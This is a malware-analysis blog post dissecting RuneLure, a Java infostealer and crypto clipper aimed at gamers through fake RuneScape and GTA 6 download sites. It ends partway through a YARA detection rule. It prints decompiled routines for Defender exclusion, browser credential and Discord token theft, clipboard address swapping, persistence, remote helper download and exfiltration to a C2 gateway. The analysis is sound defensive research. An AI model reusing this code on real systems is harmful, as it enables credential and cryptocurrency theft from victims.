---
title: "Analysis of RuneLure: A Java infostealer targeting gamers"
source: https://blog.rc4.io/blog/runelure
source_host: blog.rc4.io
clip_date: 2026-12-29T10:31:24+08:00
trace_id: 9c29ffcc-beef-47a6-ac0f-6de338b6a5f9
content_hash: 2308717cf9300f1f60f23a3e91b9e853c07a829386fcaa80ebfb1e60d1208609
status: synced
tags: []
series: null
feed_source: arc4·恶意软件分析
ai_summary: null
ai_summary_style: null
images_status:
  total: 1
  succeeded: 1
  failed_urls: []
notion_page_id: 44575244-d011-8104-9c3c-dc43c246d62f
ioc:
  cves: []
  cwes: []
  hashes:
    - 1680154a48fd76abbfc256b8e4bfc2f18188aef651e9ba6737884ef75c4a1b39
    - 1d998256b8179692151677a847a645f6abaeac38e3f1453731a1ba4c5a29574f
    - 24f986fb40b95125f67527b4a1d7f1b1eacea05c
    - 465679e6681b6a710da93b28792c11dc434908449ea5da99e519680accee8ec8
    - 4d403b3aa31dc391121ded10201bce6a45ab75f7d85e86b2465afa68e3698e4d
    - 4f01d9e27ee8f71c2cfd871beb668238d3fb62b69178c91aa9791f9ab188de5c
    - 62f6920d93bb1dc803897687a76ae666bf2816f390253a0dfac20b65169f44e1
    - b672e4feccb405ba428f7cf7805245e897c9ea7b313e951b54341c8819e1bfcb
    - da8dbaff6707243d6771d6cc2d3b205f8cfe4d8f13fd433dceeb4add48263f29
    - dc00a320f9c3e1470d1f6f6ec6253701f71609962d82490efceb892deec603d6
    - e6193a980d73c45dc54d2b0ea7fff3a7
  domains:
    - api.adoptium.net
    - gta6pcedition.com
    - runeliteplus.net
    - runewild.org
  tools: []
  techniques: []
---

## Overview

Over the past week, I have been tracking the latest iteration of what I call **RuneLure** - a Java infostealer and clipboard-hijacker family - distributed through 4 different lure sites: “RuneWild,” the name of a defunct RuneScape Private Server (RSPS), “Ikov,” also the name of a defunct RSPS, “TriBot,” the name of a defunct RuneScape botting client, and - oddly enough - a fake GTA 6 “PC Edition.”

Initial infection is the same across all 4 of these sites - they get you to download and run a malicious.jar file. For RuneScape, that makes sense, as it’s written in Java and so are legitimate clients for it. GTA 6 - I guess they were trying something new? They didn’t even bother scrubbing the RuneScape DNA out of `GTA6.jar`, either: it installs persistence as `JagexLauncher` and still tries to backdoor the victim’s local RuneLite [1](#fn:1) install. Regardless of which site you download it from, you end up with a roughly ~17MB fat JAR obfuscated with [Skidfuscator](https://github.com/skidfuscatordev/skidfuscator-java-obfuscator), an open-source Java obfuscator. Amusingly - despite running their code through a fairly heavy bytecode obfuscator, the purveyors of this malware family managed to immediately betray its maliciousness; since they never enabled class or method renaming, it becomes painfully obvious what it does the moment you list its contents:

```console
$ unzip -l RuneWild.jar | grep -vE ' (com|org|META-INF)/'
Archive:  RuneWild.jar
  Length      Date    Time    Name
---------  ---------- -----   ----
    49310  2026-12-02 20:29   Main$ABEDecrypt.class
    78948  2026-12-02 20:29   Main$BrowserGrab.class
    18964  2026-12-02 20:29   Main$Clipper.class
    16900  2026-12-02 20:29   Main$Config.class
    52442  2026-12-02 20:29   Main$Discord.class
    60888  2026-12-02 20:29   Main$Exfil.class
    16189  2026-12-02 20:29   Main$FileCollector.class
     8852  2026-12-02 20:29   Main$FileUtil.class
    56658  2026-12-02 20:29   Main$Persist.class
    22316  2026-12-02 20:29   Main$RuneLite.class
    14970  2026-12-02 20:29   Main$Screenshot.class
    19935  2026-12-02 20:29   Main$Splash$Bar.class
     7733  2026-12-02 20:29   Main$Splash.class
     6126  2026-12-02 20:29   Main$Stats.class
    17576  2026-12-02 20:29   Main$SysInfo.class
    87461  2026-12-02 20:29   Main$Wallets.class
    78399  2026-12-02 20:29   Main.class
      309  2026-12-02 20:29   hyaoclocrgxptpqo/vnsjtwejeckigsbv.class
```

If you’re a math prodigy, you may have noticed that the numbers above don’t add up to anywhere near 17MB, and are wondering where the rest of the JAR went. Worry not, friends: the author has helpfully ensured their malware is (partially) compatible with every ISA known to man:

```console
$ unzip -l RuneWild.jar | grep -E 'libjnidispatch' | head -n 10
   613529  2023-02-23 18:37   com/sun/jna/aix-ppc/libjnidispatch.a
   657031  2023-02-23 18:41   com/sun/jna/aix-ppc64/libjnidispatch.a
   159800  2023-02-23 18:41   com/sun/jna/darwin-aarch64/libjnidispatch.jnilib
   107392  2023-02-23 09:33   com/sun/jna/darwin-x86-64/libjnidispatch.jnilib
   109718  2023-02-23 20:27   com/sun/jna/freebsd-x86/libjnidispatch.so
   121307  2023-02-23 20:26   com/sun/jna/freebsd-x86-64/libjnidispatch.so
   162288  2023-02-22 21:12   com/sun/jna/linux-aarch64/libjnidispatch.so
   130788  2023-02-22 21:15   com/sun/jna/linux-arm/libjnidispatch.so
   139472  2023-02-22 21:19   com/sun/jna/linux-armel/libjnidispatch.so
   374632  2023-02-23 18:17   com/sun/jna/linux-loongarch64/libjnidispatch.so
```

Anyone trying to bot OSRS on LoongArch64 or AIX PowerPC would get totally owned - if the rest of the stealer didn’t assume it was running on Windows, at least…

Something interesting I noticed while tracking RuneLure is how out of sync the four lure site builds are, making it pretty obvious the build automation is set up by hand by relatively inexperienced operators. They are all clearly run by the same group - sharing the exact same codebase, clipper wallets, and C2 domains - yet each site gets updated on its own schedule with different obfuscation passes and build characteristics.

Regardless of which lure site you pull from or which build happens to be live, though, all of them work in basically the same way - starting with the same Skidfuscator layer.

### Breaking Skidfuscator

Skidfuscator’s fingerprints are recognizable almost immediately: there is a tiny 309-byte randomly-named helper class (`hyaoclocrgxptpqo/vnsjtwejeckigsbv.class` here) which contains a few `(I)I` bit-mixing functions for opaque `lookupswitch` control-flow predicates, static `String[] nothing_to_see_here` arrays full of…questionable Unicode Braille art, and an extra trailing `int` parameter tacked onto methods which carries predicate state.

For string constants, Skidfuscator encrypts each class file in one of two ways:

1.  **A per-class XOR key** - Each string is stored as a static `()[B` byte-array method and XORed at runtime against both a class-level `byte[]` key and the ASCII decimal bytes of the current control-flow predicate integer, then decoded as `UTF_16`.
2.  **A shared `CharBuffer` string pool** - A single big `byte[]` is loaded in `<clinit>` via `ByteBuffer.wrap(raw).asCharBuffer().toString()`. Each string site passes an 8-byte `(length, offset)` header to slice out a substring, converts it to `UTF_16BE`, and XORs those bytes with the decimal string of the predicate integer.

Because Skidfuscator’s opaque switches tend to make decompilers like Vineflower hang, I worked with Neon to develop an [OW2 ASM](https://asm.ow2.io/index.html) -based worklist script that propagates the predicate integer across basic blocks and evaluates the string decryptors statically, which resolves the encrypted strings in seconds:

```text
CLASS: Main$Config (scheme=xor, dec=tawcmvmqjw)
  METHOD <clinit>()V (17/17)
    @87  => "XEBAREcOGxtGQVpRQ11YUBpbRlMbU1VZUVJdWFFHWlFDG1NVQFFDVU0aRFxE"
    @98  => "XEBAREcOGxtGQVpRQ11YUBpbRlMbU1VZUVJdWFFHWlFDG2ZBWlF4XUBRGlFMUQ=="
    @109 => "XEBAREcOGxtGQVpRQ11YUBpbRlMbU1VZUVJdWFFHWlFDG1VWURpRTFE="
    @120 => "VgwFDQcFDAIHAAYDAw0CDAUABw=="
    @131 => "BEwGAFINDAJSVgAEdg0BBQYBUgIDAQYDdgBVBXADUgVWBXFVV3FVBAFX"
```

In older builds (like TriBot’s), this script would give you the plaintext of the strings immediately. Starting on December 2, the operator added a pre-compilation wrapper to some builds that passes every string literal through a build-specific method in `Main` (here `Main.d18634_277961450`, reached from inner classes via `Main.access$000`). Decompiling `Main$Config.<clinit>` with CFR shows the call chain clearly:

```java
GATEWAY_URL = Main.access$000(Main.Config.bwcdekoibm(Main.Config.eolefjyzesbetwl(), n), 762113776);
EXE_URL     = Main.access$000(Main.Config.bwcdekoibm(Main.Config.wiqmfnogvmlinlb(), n), 762113776);
ABE_URL     = Main.access$000(Main.Config.bwcdekoibm(Main.Config.vhbzjwbbhmwrled(), n), 762113776);
BUILD       = Main.access$000(Main.Config.bwcdekoibm(Main.Config.uggbkwsrvriqfit(), n), 762113776);
```

And what is `Main.d18634_277961450` actually doing?

```java
private static String d18634_277961450(String s) {
    byte[] b = Base64.getDecoder().decode(s);
    for (int i = 0; i < b.length; i++) {
        b[i] = (byte) (b[i] ^ 0x34);
    }
    return new String(b, StandardCharsets.UTF_8);
}
```

Base64 + XOR with a single-byte key.

To their credit, they *do* rotate the XOR key on each automated rebuild (a `RuneWild.jar` sample I pulled three hours earlier used the ultra-stealthy key of… `0x01`). On the other hand, their builder helpfully drops a 30-byte nonce file in `META-INF` containing the build ID with the decimal XOR key (`0x34 == 52`) right alongside it:

```console
$ unzip -p RuneWild.jar META-INF/f8193_1863415892.bin
b819318634277968143 25989 52
```

Decoding `Main$Config` can be done in one line of Python and spits the whole config straight back out (defanged here):

```python
>>> import base64
>>> dec = lambda s: bytes(b ^ 0x34 for b in base64.b64decode(s)).decode()
>>> dec("XEBAREcOGxtGQVpRQ11YUBpbRlMbU1VZUVJdWFFHWlFDG1NVQFFDVU0aRFxE")
'hxxps://runewild[.]org/gamefilesnew/gateway.php'
>>> dec("VgwFDQcFDAIHAAYDAw0CDAUABw==")
'b819318634277968143'
>>> dec("BEwGAFINDAJSVgAEdg0BBQYBUgIDAQYDdgBVBXADUgVWBXFVV3FVBAFX")
'0x24f986fb40B95125f67527B4a1D7f1b1EacEa05c'
```

### The Second Obfuscation Pass

Diffing the December 2 `RuneWild.jar` and `Ikov.jar` samples side by side makes that uneven build pipeline obvious. Both were compiled in the exact same `8:29 PM UTC` batch run on December 2: identical Build ID (`b819318634277968143`), identical XOR key (`0x34`), identical generated junk method names, identical 30-byte `META-INF` nonce contents, and identical clipper wallets. Out of 454 unique decrypted strings, 451 are identical - only the three C2/download URLs in `Main$Config` change (`tribot[.]co[.]uk` and `runeliteplus[.]net` in Ikov, vs. `runewild[.]org` in RuneWild).

What *did* differ between the two `8:29 PM UTC` builds was a funny surprise. While hashing all the third-party library classes in `RuneWild.jar`, three totally benign classes - `org/graalvm/home/HomeFinderFeature.class`, `org/slf4j/LoggerFactory.class`, and `org/slf4j/MDC.class` - came back with modified SHA-256 hashes despite having the exact same file sizes as in `Ikov.jar`. Running `javap -v` cleared up the mystery:

```diff
--- Ikov.jar / org/slf4j/MDC.class
+++ RuneWild.jar / org/slf4j/MDC.class
-#23 = Utf8  MDCAdapter cannot be null. See also http://www.slf4j.org/codes.html#null_MDCA
+#23 = Utf8  MDCAdapter cannot be null. See also xxxxxxxwww.slf4j.org/codes.html#null_MDCA
-#93 = Utf8  http://www.slf4j.org/codes.html#null_MDCA
+#93 = Utf8  xxxxxxxwww.slf4j.org/codes.html#null_MDCA
```

The author bolted a post-build script onto `RuneWild.jar` that strips `META-INF/maven/*` and JNA `package.html` files, then blindly find-and-replaces literal `https://` and `http://` across every `.class` file in the JAR with `xxxxxxxx` and `xxxxxxx`. Keeping the byte lengths identical stopped them from corrupting the Java constant pool, so it actually loads fine - even if scrubbing SLF4J’s homepage URLs while leaving `Main$ABEDecrypt.class` out in the open is a bit of an odd priority.

That same `RuneWild.jar` post-build step also signs the archive with `jarsigner`:

```console
$ openssl pkcs7 -inform DER -in META-INF/RW.RSA -print_certs | openssl x509 -noout -subject -issuer -serial -dates -fingerprint -sha256
subject=CN=RuneWild
issuer=CN=RuneWild
serial=093DB5882FDDE90B
notBefore=Dec  2 09:25:15 2026 GMT
notAfter=Nov 29 09:25:15 2036 GMT
sha256 Fingerprint=9B:83:85:55:EA:6F:B0:37:4F:B5:5E:E8:8E:20:1D:B2:30:BF:C6:B7:F0:FB:7F:F5:AD:32:4B:B8:DC:AE:23:89
```

Both analyzed `RuneWild.jar` rebuilds used this exact same self-signed certificate. Rebuilding every few hours to churn the file hash while stamping every archive with the same self-signed keystore kind of defeats the purpose, but hey - makes pivoting easy.

## Execution Flow

Once you get past Skidfuscator’s control-flow noise, the stealer itself is pretty plain Java. `Main.main()` silences SLF4J and calls `isStartupRun()`, which checks whether the running JAR is already executing out of `%LOCALAPPDATA%\JagexLauncher\JagexLauncher.jar` - the path it copies itself to and points all of its persistence hooks at during first run. If it isn’t running from there yet, it executes the initial infection routine (`Main.initial()`); if it is, it skips the UI and goes straight into its background beacon loop (`Main.beacon()`).

### First Run: Watching Your Own Data Get Stolen

On first execution, `Main.initial()` throws up a fake Swing splash screen displaying `"Loading..."` and `"Preparing your session"` - generic enough that they don’t even have to change the branding between RuneWild, Ikov, TriBot, and GTA 6:

![RuneLure's generic splash screen shown during initial execution](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ea22b0f50439d133.webp)

Each theft module runs inside a `phase(name, runnable)` wrapper that swallows errors and calls `Splash.tick()`, so the victim literally watches the progression of the infostealer stealing their info:

```java
static void initial() {
    Splash.show();
    File staging = new File(System.getProperty("java.io.tmpdir"), ".jc");
    File installedJar = null;
    try { installedJar = Persist.install(); } catch (Throwable ignored) {}
    killStaleBeacons();

    Stats.publicIp = SysInfo.publicIp();
    Stats.hostname = resolveHostnameOrUsername();
    FileUtil.wipeDir(staging);
    staging.mkdirs();

    phase("av-exclusion", () -> addDefenderExclusion(staging));
    phase("sysinfo",      () -> FileUtil.write(new File(staging, "sys.txt"), SysInfo.collect()));
    phase("clipper",      () -> startDaemon(new Clipper()));
    phase("screenshot",   () -> {
        File png = new File(staging, "screen.png");
        Screenshot.capture(png.getPath());
        Exfil.postScreenshot(png, Stats.zipName().replace(".zip", ".png"));
        png.delete();
    });

    List<String> relaunchList = new ArrayList<>();
    phase("browsers", () -> {
        relaunchList.addAll(BrowserGrab.runningBrowserPaths());
        BrowserGrab.killBrowsers();
        sleep(1000L);
        BrowserGrab.run(staging.getPath());
    });
    phase("wallets",  () -> Wallets.run(staging.getPath()));
    phase("discord",  () -> Discord.run(staging.getPath()));
    phase("docs",     () -> FileCollector.collect(staging.getPath()));
    phase("relaunch", () -> BrowserGrab.relaunch(relaunchList));

    String report = buildReport("FIRST RUN", RuneLite.install());
    phase("exfil", () -> Exfil.sendAll(staging, report, Stats.zipName()));
    FileUtil.wipeDir(staging);

    if (installedJar != null) {
        new ProcessBuilder(javaExe(), "-jar", installedJar.getAbsolutePath()).start();
        waitForBeaconHeartbeat(10_000L, 8_000L); // polls %TEMP%\.rlbeat
    }
    Splash.finish(); // "Failed to load" / "Please try again later..."
    System.exit(0);
}
```

### Setup: Persistence and Stale Beacon Cleanup

`Main$Persist.install()` copies the JAR to `%LOCALAPPDATA%\JagexLauncher\JagexLauncher.jar` and drops four persistence hooks: a Startup-folder VBScript (`JagexLauncher.vbs`), an `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\JagexLauncher` registry key, a logon scheduled task (`JagexLauncherUpdate`), and a 20-minute watchdog scheduled task (`JagexLauncherWatch`). Talk about belt and suspenders!

In older builds like `Tribot.jar`, `JagexLauncher.vbs` was just a two-line `WScript.Shell` stub pointing at whichever `javaw.exe` existed during infection. On December 2 (in both `RuneWild.jar` and `Ikov.jar`), they replaced it with `Main$Persist.buildLauncherVbs()`, which writes a whopping *57-line* VBScript that hunts for `javaw.exe` across a handful of hardcoded paths - and if it doesn’t find one, spawns hidden PowerShell to download and unzip Eclipse Temurin JRE 17 straight from Adoptium:

```vbscript
Set sh  = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

dirPath = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%") & "\JagexLauncher"
jarPath = "<absolute path to JagexLauncher.jar>"

If Not fso.FileExists(jarPath) Then WScript.Quit

javaw = ""
p = dirPath & "\jre\bin\javaw.exe"
If fso.FileExists(p) Then javaw = p

If javaw = "" Then
    p = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%") & "\runelite\jre\bin\javaw.exe"
    If fso.FileExists(p) Then javaw = p
End If

If javaw = "" Then
    For Each base In Array("C:\Program Files\Eclipse Adoptium", "C:\Program Files\Java", "C:\Program Files (x86)\Java")
        If javaw = "" And fso.FolderExists(base) Then
            For Each vdir In fso.GetFolder(base).SubFolders
                p = base & "\" & vdir.Name & "\bin\javaw.exe"
                If fso.FileExists(p) Then
                    javaw = p
                    Exit For
                End If
            Next
        End If
    Next
End If

If javaw = "" Then
    zipPath = dirPath & "\jre.zip"
    tmpDir  = dirPath & "\_jre"
    jhome   = dirPath & "\jre"
    url     = "hxxps://api[.]adoptium[.]net/v3/binary/latest/17/ga/windows/x64/jre/hotspot/normal/eclipse"

    ps = "$ProgressPreference='SilentlyContinue';" _
       & "New-Item -ItemType Directory -Force -Path '" & jhome & "','" & tmpDir & "' | Out-Null;" _
       & "Invoke-WebRequest -UseBasicParsing '" & url & "' -OutFile '" & zipPath & "';" _
       & "Expand-Archive -Force '" & zipPath & "' '" & tmpDir & "';" _
       & "$d = Get-ChildItem '" & tmpDir & "' -Directory | Select-Object -First 1;" _
       & "Move-Item -Force (Join-Path $d.FullName '*') '" & jhome & "';" _
       & "Remove-Item -Recurse -Force '" & tmpDir & "','" & zipPath & "'"

    sh.Run "powershell -NoProfile -WindowStyle Hidden -Command """ & ps & """", 0, True
    p = jhome & "\bin\javaw.exe"
    If fso.FileExists(p) Then javaw = p
End If

If javaw = "" Then javaw = "javaw.exe"
sh.CurrentDirectory = dirPath
sh.Run """" & javaw & """ -jar """ & jarPath & """", 0, False
```

Think about that for a second: this script is generated *by a running JVM*, on a host that presumably already had Java installed globally in order to run the downloaded `.jar` in the first place. That makes the 40+ MB Adoptium download branch all the more confusing - the only way it even fires is if that global install happens to live outside those three hardcoded `Program Files` folders, since the script doesn’t even bother checking `%PATH%` …

Between the neatly column-aligned variable assignments and bloating `Main$Persist.class` from ~15 KB to ~57 KB by storing all 57 lines as individual double-encrypted strings, it reads a lot like someone pointing an LLM at the persistence script and telling it to “make no mistakes” - completely missing that the fallback case it’s guarding against is basically impossible.

Right after persistence, `killStaleBeacons()` runs `wmic process where "name='javaw.exe'" get ProcessId,CommandLine /format:list` and `taskkill /F /PID` on any older `JagexLauncher` JVM so re-infections clean up after themselves. Relying on `wmic` here - and again in the `browsers` phase below - is a funny tell on its own: Microsoft disabled `wmic` by default in clean Windows 11 23H2/24H2 installs, uninstalled it on 25H2 upgrades, and stripped both the binary and its Feature on Demand option across supported Windows 11 builds in its August–September 2026 updates, strongly suggesting the operators are using Windows 10 or an unpatched Windows 11 box. More broadly, shelling out to `wmic`, `taskkill`, `tasklist`, `powershell`, `ipconfig`, `netsh`, and `schtasks` for so much of its core logic - inside a JAR that already bundles 13.5 MB of JNA and runs on a JVM with `ProcessHandle` built in - is pretty amateurish.

## Stealer Phases

### av-exclusion and sysinfo

First up, `av-exclusion` blindly fires `powershell -NoProfile -Command Add-MpPreference -ExclusionPath '%TEMP%\.jc'` without any elevation or privilege check - on a standard Windows user account (or anything with Tamper Protection), this just fails silently. Guess it was worth a shot, though.

Next, `Main$SysInfo` gathers basic host recon into `sys.txt`, dumping `ipconfig /all`, plaintext Wi-Fi passwords (`netsh wlan show profile name="..." key=clear`), and the victim’s public IP from `api.ipify.org`.

### clipper

`Main$Clipper` starts on a background daemon thread combining a Java AWT `FlavorListener` with a 400 ms polling loop, swapping clipboard addresses across seven cryptocurrency families:

```java
static final Map<Pattern, String> MAP = new LinkedHashMap<>();
static {
    MAP.put(Pattern.compile("\\b0x[a-fA-F0-9]{40}\\b"), Config.W_ETH);
    MAP.put(Pattern.compile("\\b(bc1[a-z0-9]{25,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\\b"), Config.W_BTC);
    MAP.put(Pattern.compile("\\bT[1-9A-HJ-NP-Za-km-z]{33}\\b"), Config.W_TRX);
    MAP.put(Pattern.compile("\\b(ltc1[a-z0-9]{25,62}|[LM3][a-km-zA-HJ-NP-Z1-9]{25,34})\\b"), Config.W_LTC);
    MAP.put(Pattern.compile("\\br[1-9A-HJ-NP-Za-km-z]{24,34}\\b"), Config.W_XRP);
    MAP.put(Pattern.compile("\\bD[5-9A-HJ-NP-Za-km-z]{33}\\b"), Config.W_DOGE);
    MAP.put(Pattern.compile("\\b[1-9A-HJ-NP-Za-km-z]{32,44}\\b"), Config.W_SOL);
}

public void run() {
    Clipboard cb = Toolkit.getDefaultToolkit().getSystemClipboard();
    cb.addFlavorListener(e -> check(cb));
    while (true) {
        Thread.sleep(400L);
        check(cb);
    }
}
```

### screenshot

`Main$Screenshot` captures a screenshot of the victim’s primary display to `screen.png`, immediately POSTs it straight to `gateway.php`, and deletes the file. Instead of just using `java.awt.Robot.createScreenCapture()` (even though they’re already importing `java.awt` for `Main$Clipper`!), they invoke hidden PowerShell to run this one-liner (line breaks added for readability) - totally the least suspicious way of doing things:

```powershell
Add-Type -AssemblyName System.Windows.Forms,System.Drawing
$b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$img=New-Object System.Drawing.Bitmap $b.Width,$b.Height
$g=[System.Drawing.Graphics]::FromImage($img)
$g.CopyFromScreen($b.Location,[System.Drawing.Point]::Empty,$b.Size)
$img.Save('<path>',[System.Drawing.Imaging.ImageFormat]::Png)
```

### browsers and relaunch

`Main$BrowserGrab` targets Firefox (`logins.json`, `key4.db`, `logins-backup.json`) and five Chromium browsers: Chrome, Edge, Brave, Opera, and - newly added in the December 2 builds - Opera GX (I guess the YouTube ads work!).

To avoid SQLite file locks on first run, it grabs open browser paths via `wmic`, kills every open browser with `taskkill /F /IM`, harvests `Login Data` and `Cookies` / `Network\Cookies`, and then reopens them a few phases later in `relaunch` - because the browser you literally *just* used to download a sketchy `.jar` crashing and reopening is *totally not suspicious at all.* Even better: on Windows 11 machines without `wmic`, `runningBrowserPaths()` just fails silently - so the stealer just kills your browser and never actually relaunches it.

For credential decryption, it pulls the master key from `Local State` and queries `SELECT origin_url, username_value, password_value FROM logins` via `sqlite-jdbc` to decrypt `v10` / `v11` AES-GCM rows. For Chromium `v20` with [App-Bound Encryption](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html), `Main$ABEDecrypt` fires another unprivileged `Add-MpPreference` call, downloads `abe.exe` - a UPX-packed build of `@xaitax` ’s open-source [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption) - into `%TEMP%\Microsoft.Update.<rand>.exe`, runs it against a staging directory, and scrapes both the 64-hex-character key from stdout and any decrypted JSON login blobs written to disk:

```java
static byte[] getKey(String browserName, String outBase) throws IOException {
    File outDir = new File(outBase, "abe_" + browserName);
    File helper = new File(System.getProperty("java.io.tmpdir"),
                           "Microsoft.Update." + new Random().nextInt(999999) + ".exe");

    Runtime.getRuntime().exec(new String[] {
        "powershell", "-NoProfile", "-Command",
        "Add-MpPreference -ExclusionPath '" + System.getProperty("java.io.tmpdir") + "'"
    }).waitFor();

    downloadFile(Config.ABE_URL, helper);
    outDir.mkdirs();

    Process p = new ProcessBuilder(
            helper.getAbsolutePath(), "-k", "-v", "--output-path", outDir.getAbsolutePath(), browserName)
        .directory(helper.getParentFile())
        .redirectErrorStream(true)
        .start();

    String stdout = readAllLines(p.getInputStream());
    p.waitFor(120, TimeUnit.SECONDS);
    helper.delete();

    Matcher m = Pattern.compile("\\b([0-9A-Fa-f]{64})\\b").matcher(stdout);
    return m.find() ? hexToBytes(m.group(1)) : null;
}
```

And yes - `Main$BrowserGrab.run()` calls this function *inside the per-browser loop.* That means for every installed Chromium derivative on the host, it fires `Add-MpPreference` again, downloads the same `abe.exe` binary to a new `Microsoft.Update.<rand>.exe` filename, runs it for that single browser, and immediately deletes it - only to re-download the exact same file on the next iteration… **and** repeats this whole dance every 15 minutes in beacon mode whenever browsers are closed.

Once `getKey()` finishes, `Main$ABEDecrypt.harvestPasswords()` walks `abe_<browser>/` for files whose names contain `password` or `login`, *regex-matches JSON objects* for `url`, `user` / `username` / `login`, and `pass` / `password` fields, and appends deduplicated entries to `passwords.txt`.

### wallets, discord, and docs

The remaining three harvesting phases are standard commodity stealer code:

-   **`wallets` (`Main$Wallets`):** Steals crypto wallets from 20 different supported desktop wallet applications [2](#fn:2) and 32 browser wallet extensions [3](#fn:3).
-   **`discord` (`Main$Discord`):** Digs through Discord LevelDB files for plaintext and encrypted Discord tokens, then checks each one by invoking `https://discord.com/api/v9/users/@me` to confirm they work.
-   **`docs` (`Main$FileCollector`):** Recursively copies files up to 5 MB matching 13 extensions (`.txt`, `.doc`, `.docx`, `.pdf`, `.xls`, `.xlsx`, `.ppt`, `.pptx`, `.odt`, `.rtf`, `.csv`, `.md`, and `.kdbx` KeePass databases) from the `Desktop`, `Documents`, `Downloads`, `OneDrive`, `Dropbox`, and `Google Drive` folders.

### RuneLite Replacement and exfil

Right before exfiltration, `Main.buildReport()` calls `Main$RuneLite.install()` (which also runs on every 15-minute beacon cycle) to backdoor `%LOCALAPPDATA%\RuneLite\RuneLite.exe` with the attacker’s trojanized copy from `Config.EXE_URL`. How does it check whether it already replaced the legitimate client? It doesn’t check a hash or signature - it just checks if `RuneLite.exe` is already over 1 MiB (since their builds are several MB, and the real `RuneLite.exe` is a couple hundred KB):

```java
static String install() {
    File dir = new File(Main.localAppData(), "RuneLite");
    File exe = new File(dir, "RuneLite.exe");
    if (!dir.exists()) dir.mkdirs();

    if (exe.exists() && exe.length() >= 1_048_576L) {
        return "Our RuneLite over 1MB — skipping";
    }
    if (exe.exists()) {
        exe.renameTo(new File(dir, "RuneLite.exe.bak-" + (System.currentTimeMillis() / 1000L)));
    }
    HttpURLConnection conn = (HttpURLConnection) new URL(Config.EXE_URL).openConnection();
    conn.setConnectTimeout(20_000);
    conn.setReadTimeout(90_000);
    conn.setRequestProperty("User-Agent", "Mozilla/5.0");
    if (conn.getResponseCode() != 200) {
        return "Failed to replace RuneLite — download HTTP " + conn.getResponseCode();
    }
    return "Replaced RuneLite — new " + exe.length() + " bytes";
}
```

The trojanized RuneLite build is worth its own post, which I’ll cover it in a Part 2. The short version: it’s an unsigned Launch4j-wrapped trojanized RuneLite client build that pulls a malicious Stage-3 RuneLite client JAR and - rather predictably - steals Jagex account credentials.

Finally, the `exfil` phase zips up the staging directory and uploads it to Gofile (`https://upload.gofile.io/uploadfile`), posting the resulting URL and an HTML-formatted Telegram summary to `gateway.php`. If, somehow, the Gofile upload fails, it falls back to POSTing the raw `.zip` straight to `gateway.php`:

```java
static void sendAll(File stagingDir, String reportHtml, String zipFilename) {
    File zip = new File(stagingDir.getAbsolutePath() + ".zip");
    zipDir(stagingDir, zip.getPath());
    if (!zip.exists() || zip.length() == 0) {
        postToGateway("zip-failed", reportHtml);
        return;
    }
    String gofileLink = uploadGofile(zip, zipFilename);
    if (gofileLink != null) {
        postToGateway(gofileLink, reportHtml);
    } else {
        postZipDirect(zip, reportHtml, zipFilename);
    }
    zip.delete();
}
```

The `report` field built by `Main.buildReport()` is formatted directly for Telegram HTML rendering before `gateway.php` forwards it on:

```html
<b>🖥 PC:</b> {hostname}
<b>🌐 IP:</b> <code>{publicIp}</code>
<b>👤 User:</b> {username}
<b>⏱ Time:</b> {timestamp}
<b>📌 Mode:</b> FIRST RUN
<b>📋 Clipper:</b> ✅ enabled 🔎 <b>Browsers:</b> {browsers} 🔑 <b>Passwords:</b> {passwords} 🍪 <b
>Cookies:</b> {cookies} 💼 <b>Wallet extensions:</b> {walletExtensions} 🖥 <b>Desktop wallets:</b>
{desktopWallets} 💬 <b>Discord tokens:</b> {discordTokens} 📄 <b>Documents:</b> {documents}
<b>🏷 Build:</b> {build ID} 🎮 RuneLite: Replaced RuneLite — new {bytes} bytes
```

### The 15-Minute Beacon Loop

Once `exfil` finishes and wipes its staging directory `%TEMP%\.jc`, `initial()` spawns the persisted `JagexLauncher.jar` copy, polls `%TEMP%\.rlbeat` for up to 10 seconds to make sure the background beacon came alive, flashes `"Failed to load"` / `"Please try again later.."`, and exits.

When `JagexLauncher.jar` launches from the persistence directory, `Main.beacon()` uses `%TEMP%\.rlbeat` as a crude mutex: if `.rlbeat` was modified less than 150 seconds ago, the new instance exits immediately so the 20-minute `JagexLauncherWatch` task doesn’t pile up dozens of `javaw.exe` processes. How polite of them. Otherwise, it spins up a thread that touches `.rlbeat` every 45 seconds, starts the clipboard hijacker, and executes `beaconOnce()` every 15 minutes (staging in `%TEMP%\.jb`):

```java
static void beaconOnce(String stagingPath) {
    resetStats();
    File staging = new File(stagingPath);
    FileUtil.wipeDir(staging);
    staging.mkdirs();

    // Only steal from browsers if none are currently open
    if (!BrowserGrab.anyRunning()) {
        phase("browsers(beacon)", () -> BrowserGrab.run(stagingPath));
    }
    phase("wallets(beacon)",    () -> Wallets.run(stagingPath));
    phase("discord(beacon)",    () -> Discord.run(stagingPath));
    phase("docs(beacon)",       () -> FileCollector.collect(stagingPath));
    phase("sysinfo(beacon)",    () -> FileUtil.write(new File(staging, "sys.txt"), SysInfo.collect()));
    phase("screenshot(beacon)", () -> captureAndPostScreenshot(staging));

    String report = buildReport("RUNNING FROM STARTUP", RuneLite.install());
    phase("exfil(beacon)", () -> Exfil.sendAll(staging, report, buildZipName()));
}
```

Checking `!BrowserGrab.anyRunning()` in beacon mode is actually one of the few signs of restraint in the entire codebase - force-closing someone’s browser once during install is sketchy enough; doing it every 15 minutes would have even the biggest of rubes nuking their PC.

## Detection

Since they churn hashes every few hours yet leave all 17 inner class names completely intact in the ZIP central directory, a YARA rule is trivial:

```yara
rule MAL_Java_RuneWild_Stealer_JAR {
    meta:
        description = "Detects RuneLure Java infostealer/clipper fat-JAR builds"
        date = "2026-12-02"
        yarahub_reference_md5 = "e6193a980d73c45dc54d2b0ea7fff3a7"
        yarahub_uuid = "a734ddab-24b7-453f-a5aa-357194e3b4a7"
        yarahub_license = "CC BY 4.0"
        yarahub_rule_matching_tlp = "TLP:WHITE"
        yarahub_rule_sharing_tlp = "TLP:WHITE"
    strings:
        $c_abe = "Main$ABEDecrypt.class" ascii
        $c_browser = "Main$BrowserGrab.class" ascii
        $c_clipper = "Main$Clipper.class" ascii
